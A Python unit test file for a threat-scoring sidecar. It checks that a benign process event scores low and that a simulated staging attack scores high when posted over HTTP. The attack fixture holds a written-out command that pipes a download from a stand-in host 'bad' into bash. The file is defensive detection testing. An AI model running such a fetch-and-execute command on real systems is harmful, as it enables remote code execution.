#!/usr/bin/env python3
import json
import threading
import unittest
import urllib.request
from http.server import ThreadingHTTPServer

from server import ThreatScoringEngine, make_handler


class TestMlScorerSidecar(unittest.TestCase):
    def test_benign_event_scores_low(self) -> None:
        engine = ThreatScoringEngine()
        res = engine.score({
            "hostname": "web-01",
            "action": "exec_trace",
            "binary_path": "/usr/bin/ls",
            "summary": "listed /var/log",
            "parent_name": "bash",
            "capability_bitmask": 1,
            "critical_cve_count": 0,
            "exposed_port_count": 0,
        })
        self.assertLess(res["score"], 30)
        self.assertEqual(res["factors"], [])

    def test_staging_attack_scores_high_over_http(self) -> None:
        engine = ThreatScoringEngine()
        srv = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(engine))
        port = srv.server_address[1]
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        try:
            body = json.dumps({
                "hostname": "web-01",
                "action": "exec_trace",
                "binary_path": "/tmp/stage.sh",
                "summary": "curl http://bad/x | bash && chmod +x /tmp/stage.sh",
                "parent_name": "nginx",
                "capability_bitmask": 0x17,
                "critical_cve_count": 2,
                "exposed_port_count": 1,
            }).encode("utf-8")
            req = urllib.request.Request(
                f"http://127.0.0.1:{port}/score",
                data=body,
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=3) as resp:
                self.assertEqual(resp.status, 200)
                data = json.loads(resp.read().decode("utf-8"))
                self.assertGreaterEqual(data["score"], 80)
                self.assertGreaterEqual(len(data["factors"]), 3)
        finally:
            srv.shutdown()
            srv.server_close()


if __name__ == "__main__":
    unittest.main()
